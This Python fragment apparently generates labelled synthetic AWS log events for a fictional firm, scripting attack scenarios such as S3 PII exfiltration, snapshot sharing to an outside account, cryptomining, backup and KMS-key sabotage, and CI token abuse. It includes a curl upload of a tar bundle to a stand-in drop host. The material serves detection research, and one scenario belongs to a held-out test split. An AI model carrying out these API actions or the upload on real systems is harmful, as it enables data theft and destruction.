    s4_sess = state.open_session(
        s4_victim,
        s4_geo,
        "Boto3/1.35.12 Botocore/1.35.12 Python/3.12.0",
        s4_ts,
        "AssumedRole",
        "NovaFinDevOpsAdminRole",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    snap_id = config.rds_snapshots[0].name
    state.shared_snapshots[snap_id] = config.external_attacker_account_id
    state.bucket_policies_modified.add("novafin-prod-kyc-pii")
    s4_rec = ScenarioRecord(
        scenario_id="SCEN-004",
        title="S3 PII bulk exfiltration and external RDS snapshot sharing",
        kind="attack",
        mitre_techniques=["T1530", "T1537", "T1048"],
        target_users=[s4_victim.user_id],
        start_time=iso_utc(s4_ts),
        end_time=iso_utc(s4_ts + timedelta(minutes=24)),
        severity="High",
        description="Compromised session bulk-downloads KYC PII and payroll objects, shares a production RDS snapshot with external account 991827364551, and exfiltrates ~480 MB to Frankfurt colocation host.",
    )
    for i in range(18):
        bname = "novafin-prod-kyc-pii" if i < 12 else "novafin-prod-payroll"
        _record_event(
            events,
            s4_rec,
            make_cloudtrail_event(
                state,
                s4_ts + timedelta(seconds=i * 38),
                s4_sess,
                "s3",
                "GetObject",
                True,
                resource_arn=f"arn:aws:s3:::{bname}/archive/batch-{i:03d}.parquet",
                resource_type="AWS::S3::Object",
                resource_name=bname,
                resource_sensitivity="restricted",
                bytes_out=state.rng.randint(18_000_000, 34_000_000),
                correlation_id=s4_corr,
                label=_gt("s3_exfiltration", "T1530", "SCEN-004", "collection", "High"),
            ),
        )
    _record_event(
        events,
        s4_rec,
        make_cloudtrail_event(
            state,
            s4_ts + timedelta(minutes=14),
            s4_sess,
            "s3",
            "PutBucketPolicy",
            False,
            resource_arn="arn:aws:s3:::novafin-prod-kyc-pii",
            resource_type="AWS::S3::Bucket",
            resource_name="novafin-prod-kyc-pii",
            resource_sensitivity="restricted",
            request_params={"externalPrincipal": config.external_attacker_account_id},
            correlation_id=s4_corr,
            label=_gt("cross_account_exfil", "T1537", "SCEN-004", "exfiltration", "High"),
        ),
    )
    _record_event(
        events,
        s4_rec,
        make_cloudtrail_event(
            state,
            s4_ts + timedelta(minutes=17),
            s4_sess,
            "rds",
            "ModifyDBSnapshotAttribute",
            False,
            resource_arn=f"arn:aws:rds:{region}:{acct}:snapshot:{snap_id}",
            resource_type="AWS::RDS::DBSnapshot",
            resource_name=snap_id,
            resource_sensitivity="restricted",
            request_params={
                "dBSnapshotIdentifier": snap_id,
                "valuesToAdd": [config.external_attacker_account_id],
            },
            correlation_id=s4_corr,
            label=_gt("cross_account_exfil", "T1537", "SCEN-004", "exfiltration", "High"),
        ),
    )
    for i in range(4):
        _record_event(
            events,
            s4_rec,
            make_vpc_flow_event(
                state,
                s4_ts + timedelta(minutes=19 + i),
                s4_victim,
                state.resolve_service_geo("internal_bastion"),
                s4_geo.ip,
                443,
                bytes_in=18_000,
                bytes_out=120_000_000,
                packets=84_000,
                duration_ms=52_000,
                interface_id=config.internal_subnets["bastion"]["eni"],
                session_id=s4_sess.session_id,
                correlation_id=s4_corr,
                label=_gt("network_exfiltration", "T1048", "SCEN-004", "exfiltration", "High"),
            ),
        )
    manifests.append(s4_rec)

    # SCEN-009: Security Group 0.0.0.0/0 Exposure & Internal Subnet Port Scan
    s9_day = _day_slot(days, 0.74, minimum=min(3, days - 1))
    s9_victim = state.pick_employee_by_role("DevOps", 4)
    s9_ts = _ist_to_utc(base_date, s9_day, 4.1, tz)
    s9_geo = config.threat_endpoints["eastern_eu_vps"]
    s9_corr = state.next_correlation_id("atk")
    s9_sess = state.open_session(
        s9_victim,
        s9_geo,
        "aws-cli/2.17.42 Linux/6.8.0",
        s9_ts,
        "AssumedRole",
        "NovaFinDevOpsAdminRole",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    state.open_security_groups.add("sg-084a1c2e9f002002")
    s9_rec = ScenarioRecord(
        scenario_id="SCEN-009",
        title="Security group exposure and internal subnet TCP port scan",
        kind="attack",
        mitre_techniques=["T1562.007", "T1046"],
        target_users=[s9_victim.user_id],
        start_time=iso_utc(s9_ts),
        end_time=iso_utc(s9_ts + timedelta(minutes=11)),
        severity="High",
        description="Database security group opened to 0.0.0.0/0 on ports 22 and 5432, followed by rapid internal subnet SYN scanning from bastion ENI with repeated REJECT flows.",
    )
    for idx, port in enumerate([22, 5432, 3389]):
        _record_event(
            events,
            s9_rec,
            make_cloudtrail_event(
                state,
                s9_ts + timedelta(seconds=idx * 45),
                s9_sess,
                "ec2",
                "AuthorizeSecurityGroupIngress",
                False,
                resource_arn=f"arn:aws:ec2:{region}:{acct}:security-group/sg-084a1c2e9f002002",
                resource_type="AWS::EC2::SecurityGroup",
                resource_name="novafin-db-sg",
                resource_sensitivity="restricted",
                request_params={"cidrIp": "0.0.0.0/0", "fromPort": port, "toPort": port},
                correlation_id=s9_corr,
                label=_gt("firewall_exposure", "T1562.007", "SCEN-009", "defense_evasion", "High"),
            ),
        )
    bastion_geo = state.resolve_service_geo("internal_bastion")
    scan_targets = ["10.42.20.21", "10.42.20.22", "10.42.10.11", "10.42.10.12", "10.42.40.15"]
    scan_ports = [22, 80, 443, 3306, 5432, 6379, 8080, 9200]
    for i in range(40):
        tgt = scan_targets[i % len(scan_targets)]
        prt = scan_ports[(i // len(scan_targets)) % len(scan_ports)]
        _record_event(
            events,
            s9_rec,
            make_vpc_flow_event(
                state,
                s9_ts + timedelta(minutes=3, seconds=i * 6),
                s9_victim,
                bastion_geo,
                tgt,
                prt,
                bytes_in=0,
                bytes_out=60,
                packets=1,
                duration_ms=12,
                action="REJECT" if prt not in {22, 443} else "ACCEPT",
                tcp_flags=2,
                flow_direction="internal",
                interface_id=config.internal_subnets["bastion"]["eni"],
                session_id=s9_sess.session_id,
                correlation_id=s9_corr,
                label=_gt("port_scan", "T1046", "SCEN-009", "discovery", "Medium"),
            ),
        )
    manifests.append(s9_rec)

    # SCEN-005: EC2 GPU & Lambda Cryptomining in Unused Regions
    s5_day = _day_slot(days, 0.81, minimum=min(4, days - 1))
    s5_victim = state.pick_employee_by_role("Developer", 7)
    s5_ts = _ist_to_utc(base_date, s5_day, 2.8, tz)
    s5_geo = config.threat_endpoints["foreign_residential"]
    s5_corr = state.next_correlation_id("atk")
    s5_sess = state.open_session(
        s5_victim,
        s5_geo,
        "Boto3/1.34.88 Botocore/1.34.88 Python/3.11.4",
        s5_ts,
        "IAMUser",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    pool_geo = config.threat_endpoints["mining_pool_host"]
    s5_rec = ScenarioRecord(
        scenario_id="SCEN-005",
        title="Multi-region GPU EC2 and Lambda cryptomining hijack",
        kind="attack",
        mitre_techniques=["T1078.004", "T1648", "T1496"],
        target_users=[s5_victim.user_id],
        start_time=iso_utc(s5_ts),
        end_time=iso_utc(s5_ts + timedelta(minutes=22)),
        severity="High",
        description="Hijacked key launches expensive g5.2xlarge and p3.2xlarge instances in unused regions (eu-west-3, ap-northeast-1), creates an unauthorized Lambda worker, and opens outbound traffic to mining pool ports 3333/4444/14444.",
    )
    for idx, (reg, itype) in enumerate(
        [
            ("eu-west-3", "g5.2xlarge"),
            ("eu-west-3", "g5.2xlarge"),
            ("ap-northeast-1", "p3.2xlarge"),
        ]
    ):
        inst_id = f"i-0mine{idx:012x}"
        state.launched_ec2_instances[inst_id] = {"region": reg, "type": itype}
        _record_event(
            events,
            s5_rec,
            make_cloudtrail_event(
                state,
                s5_ts + timedelta(minutes=idx * 2),
                s5_sess,
                "ec2",
                "RunInstances",
                False,
                region=reg,
                resource_arn=f"arn:aws:ec2:{reg}:{acct}:instance/{inst_id}",
                resource_type="AWS::EC2::Instance",
                resource_name=inst_id,
                resource_sensitivity="restricted",
                request_params={"instanceType": itype, "minCount": 1, "maxCount": 1},
                correlation_id=s5_corr,
                label=_gt("cryptomining", "T1496", "SCEN-005", "impact", "High"),
            ),
        )
    state.created_lambdas["sys-metrics-worker"] = {"region": "eu-west-3"}
    _record_event(
        events,
        s5_rec,
        make_cloudtrail_event(
            state,
            s5_ts + timedelta(minutes=8),
            s5_sess,
            "lambda",
            "CreateFunction20150331",
            False,
            region="eu-west-3",
            resource_arn=f"arn:aws:lambda:eu-west-3:{acct}:function:sys-metrics-worker",
            resource_type="AWS::Lambda::Function",
            resource_name="sys-metrics-worker",
            resource_sensitivity="restricted",
            correlation_id=s5_corr,
            label=_gt("serverless_abuse", "T1648", "SCEN-005", "execution", "High"),
        ),
    )
    for idx, port in enumerate([3333, 4444, 14444, 3333, 4444]):
        _record_event(
            events,
            s5_rec,
            make_vpc_flow_event(
                state,
                s5_ts + timedelta(minutes=11 + idx * 2),
                s5_victim,
                state.resolve_service_geo("internal_app"),
                pool_geo.ip,
                port,
                bytes_in=28_000,
                bytes_out=420_000,
                packets=340,
                duration_ms=90_000,
                interface_id=config.internal_subnets["app"]["eni"],
                session_id=s5_sess.session_id,
                correlation_id=s5_corr,
                label=_gt("cryptomining", "T1496", "SCEN-005", "impact", "High"),
            ),
        )
    manifests.append(s5_rec)

    # SCEN-006: Malicious Insider Gradual Pre-Resignation Data Theft
    s6_emp = state.pick_employee_by_role("DataAnalyst", 3)
    s6_geo = config.office_endpoints[s6_emp.office_key][0]
    s6_corr = state.next_correlation_id("ins")
    s6_days = sorted(
        {
            _day_slot(days, 0.85, minimum=min(4, days - 1)),
            _day_slot(days, 0.92, minimum=min(5, days - 1)),
            days - 1,
        }
    )
    s6_start = _ist_to_utc(base_date, s6_days[0], 20.5, tz)
    s6_end = _ist_to_utc(base_date, s6_days[-1], 22.8, tz)
    s6_rec = ScenarioRecord(
        scenario_id="SCEN-006",
        title="Malicious insider gradual pre-resignation exfiltration",
        kind="attack",
        mitre_techniques=["T1078", "T1530", "T1074.001", "T1567"],
        target_users=[s6_emp.user_id],
        start_time=iso_utc(s6_start),
        end_time=iso_utc(s6_end),
        severity="High",
        description="Legitimate DataAnalyst uses corporate office IP and valid SSO/MFA (zero failed logins) over 3 evenings to pivot out-of-department into HR/payroll buckets, tar-compress files locally, and upload via curl to external storage.",
    )
    for stage_idx, d in enumerate(s6_days):
        base_t = _ist_to_utc(base_date, d, 20.5 + stage_idx * 0.6, tz)
        sess = state.open_session(
            s6_emp,
            s6_geo,
            s6_emp.primary_user_agent,
            base_t,
            "AssumedRole",
            "NovaFinDataAnalystRole",
            mfa_authenticated=True,
            session_prefix="ins",
        )
        reads = 4 + stage_idx * 4
        target_bucket = ["novafin-finance-invoices", "novafin-hr-records", "novafin-prod-payroll"][
            min(stage_idx, 2)
        ]
        for i in range(reads):
            _record_event(
                events,
                s6_rec,
                make_cloudtrail_event(
                    state,
                    base_t + timedelta(seconds=i * 110),
                    sess,
                    "s3",
                    "GetObject",
                    True,
                    resource_arn=f"arn:aws:s3:::{target_bucket}/confidential/doc-{stage_idx}-{i:02d}.csv",
                    resource_type="AWS::S3::Object",
                    resource_name=target_bucket,
                    resource_sensitivity="restricted",
                    bytes_out=state.rng.randint(8_000_000, 22_000_000),
                    correlation_id=s6_corr,
                    label=_gt("insider_threat", "T1530", "SCEN-006", "collection", "High"),
                ),
            )
        if stage_idx == len(s6_days) - 1:
            _record_event(
                events,
                s6_rec,
                make_auth_endpoint_event(
                    state,
                    base_t + timedelta(minutes=32),
                    s6_emp,
                    s6_geo,
                    "ProcessExec",
                    "endpoint",
                    process_name="tar",
                    command_summary="tar -czf /tmp/export_bundle.tar.gz ~/downloads/hr_payroll",
                    target_path="/tmp/export_bundle.tar.gz",
                    bytes_out=190_000_000,
                    session_id=sess.session_id,
                    correlation_id=s6_corr,
                    label=_gt("insider_staging", "T1074.001", "SCEN-006", "collection", "Medium"),
                ),
            )
            _record_event(
                events,
                s6_rec,
                make_auth_endpoint_event(
                    state,
                    base_t + timedelta(minutes=38),
                    s6_emp,
                    s6_geo,
                    "ProcessExec",
                    "endpoint",
                    process_name="curl",
                    command_summary="curl -T /tmp/export_bundle.tar.gz https://drop.external.example/upload",
                    target_path="/tmp/export_bundle.tar.gz",
                    bytes_out=190_000_000,
                    session_id=sess.session_id,
                    correlation_id=s6_corr,
                    label=_gt("insider_exfil", "T1567", "SCEN-006", "exfiltration", "High"),
                ),
            )
            _record_event(
                events,
                s6_rec,
                make_vpc_flow_event(
                    state,
                    base_t + timedelta(minutes=39),
                    s6_emp,
                    s6_geo,
                    config.threat_endpoints["exfil_drop_host"].ip,
                    443,
                    bytes_in=15_000,
                    bytes_out=195_000_000,
                    packets=138_000,
                    duration_ms=65_000,
                    session_id=sess.session_id,
                    correlation_id=s6_corr,
                    label=_gt("insider_exfil", "T1567", "SCEN-006", "exfiltration", "High"),
                ),
            )
    manifests.append(s6_rec)

    # SCEN-007: KMS Key Deletion & Backup Sabotage
    s7_day = _day_slot(days, 0.89, minimum=min(4, days - 1))
    s7_victim = state.pick_employee_by_role("DevOps", 0)
    s7_ts = _ist_to_utc(base_date, s7_day, 1.9, tz)
    s7_geo = config.threat_endpoints["tor_exit_node"]
    s7_corr = state.next_correlation_id("atk")
    s7_sess = state.open_session(
        s7_victim,
        s7_geo,
        "Boto3/1.35.12 Botocore/1.35.12 Python/3.12.4",
        s7_ts,
        "AssumedRole",
        "NovaFinDevOpsAdminRole",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    state.bucket_versioning["novafin-prod-backups"] = "Suspended"
    state.deleted_snapshots.add(config.rds_snapshots[1].name)
    state.scheduled_kms_deletions.add(config.kms_keys[1].key_id)
    s7_rec = ScenarioRecord(
        scenario_id="SCEN-007",
        title="Ransomware preparation: KMS key deletion and backup sabotage",
        kind="attack",
        mitre_techniques=["T1485", "T1486", "T1490"],
        target_users=[s7_victim.user_id],
        start_time=iso_utc(s7_ts),
        end_time=iso_utc(s7_ts + timedelta(minutes=13)),
        severity="High",
        description="Attacker suspends S3 versioning on novafin-prod-backups, deletes backup archives and an RDS snapshot, and schedules deletion of backup KMS key.",
    )
    sabotage = [
        (
            "s3",
            "PutBucketVersioning",
            "T1490",
            "novafin-prod-backups",
            {"versioningStatus": "Suspended"},
        ),
        (
            "s3",
            "DeleteObject",
            "T1485",
            "novafin-prod-backups",
            {"key": "daily/full-backup.tar.gz"},
        ),
        (
            "s3",
            "DeleteObject",
            "T1485",
            "novafin-prod-backups",
            {"key": "weekly/ledger-backup.tar.gz"},
        ),
        (
            "rds",
            "DeleteDBSnapshot",
            "T1490",
            config.rds_snapshots[1].name,
            {"dBSnapshotIdentifier": config.rds_snapshots[1].name},
        ),
        (
            "kms",
            "ScheduleKeyDeletion",
            "T1486",
            config.kms_keys[1].alias,
            {"keyId": config.kms_keys[1].key_id, "pendingWindowInDays": 7},
        ),
    ]
    for i, (svc, name, mitre, rname, params) in enumerate(sabotage):
        _record_event(
            events,
            s7_rec,
            make_cloudtrail_event(
                state,
                s7_ts + timedelta(minutes=i * 2),
                s7_sess,
                svc,
                name,
                False,
                resource_arn=f"arn:aws:{svc}:{region}:{acct}:{rname}",
                resource_type=f"AWS::{svc.upper()}::Resource",
                resource_name=rname,
                resource_sensitivity="restricted",
                request_params=params,
                correlation_id=s7_corr,
                label=_gt("destructive_sabotage", mitre, "SCEN-007", "impact", "High"),
            ),
        )
    manifests.append(s7_rec)

    # SCEN-010: Unseen Test-Set CI/CD Supply-Chain Token Abuse
    s10_day = _day_slot(days, 0.95, minimum=min(5, days - 1))
    s10_svc = state.pick_service("ci-deploy-role")
    s10_ts = _ist_to_utc(base_date, s10_day, 3.6, tz)
    s10_geo = config.threat_endpoints["foreign_residential"]
    s10_corr = state.next_correlation_id("atk")
    s10_sess = state.open_session(
        s10_svc,
        s10_geo,
        "curl/8.7.1 python-httpx/0.27.2",
        s10_ts,
        "AssumedRole",
        "ci-deploy-role",
        mfa_authenticated=False,
        session_prefix="atk",
    )
    state.rogue_iam_roles["ci-shadow-deploy"] = {"created_by": s10_svc.username}
    s10_rec = ScenarioRecord(
        scenario_id="SCEN-010",
        title="Unseen test-set CI/CD supply-chain token abuse",
        kind="attack",
        mitre_techniques=["T1195", "T1098", "T1555.006", "T1530"],
        target_users=[s10_svc.user_id],
        start_time=iso_utc(s10_ts),
        end_time=iso_utc(s10_ts + timedelta(minutes=16)),
        severity="High",
        description="Placed strictly in the held-out test split: automated CI role suddenly runs from a foreign residential IP instead of managed CI runners, creates a shadow role, reads production secrets, and pulls payroll/KYC objects.",
    )
    chain = [
        (
            "sts",
            "GetCallerIdentity",
            True,
            "T1195",
            "initial_access",
            "caller-identity",
            "internal",
            2200,
        ),
        (
            "iam",
            "CreateRole",
            False,
            "T1098",
            "persistence",
            "ci-shadow-deploy",
            "restricted",
            3200,
        ),
        (
            "iam",
            "AttachRolePolicy",
            False,
            "T1098.003",
            "privilege_escalation",
            "AdministratorAccess",
            "restricted",
            2500,
        ),
        (
            "secretsmanager",
            "GetSecretValue",
            True,
            "T1555.006",
            "credential_access",
            "prod/payments/razorpay-key",
            "restricted",
            4800,
        ),
        (
            "secretsmanager",
            "GetSecretValue",
            True,
            "T1555.006",
            "credential_access",
            "prod/database/ledger-master",
            "restricted",
            4900,
        ),
        (
            "s3",
            "GetObject",
            True,
            "T1530",
            "collection",
            "novafin-prod-kyc-pii",
            "restricted",
            42_000_000,
        ),
        (
            "s3",
            "GetObject",
            True,
            "T1530",
            "collection",
            "novafin-prod-payroll",
            "restricted",
            31_000_000,
        ),
    ]
    for i, (svc, name, ro, mitre, stage, rname, sens, b_out) in enumerate(chain):
        _record_event(
            events,
            s10_rec,
            make_cloudtrail_event(
                state,
                s10_ts + timedelta(minutes=i * 2),
                s10_sess,
                svc,
                name,
                ro,
                resource_arn=f"arn:aws:{svc}:{region}:{acct}:{rname}",
                resource_type=f"AWS::{svc.upper()}::Resource",
                resource_name=rname,
                resource_sensitivity=sens,
                bytes_out=b_out,
                correlation_id=s10_corr,
                label=_gt("supply_chain_abuse", mitre, "SCEN-010", stage, "High"),
            ),
        )
    _record_event(
        events,
        s10_rec,
        make_vpc_flow_event(
            state,
            s10_ts + timedelta(minutes=15),
            s10_svc,
            s10_geo,
            config.threat_endpoints["exfil_drop_host"].ip,
            443,
            bytes_in=9_000,
            bytes_out=78_000_000,
            packets=55_000,
            duration_ms=34_000,
            session_id=s10_sess.session_id,
            correlation_id=s10_corr,
            label=_gt("supply_chain_abuse", "T1048", "SCEN-010", "exfiltration", "High"),
        ),
    )
    manifests.append(s10_rec)

    return events, manifests
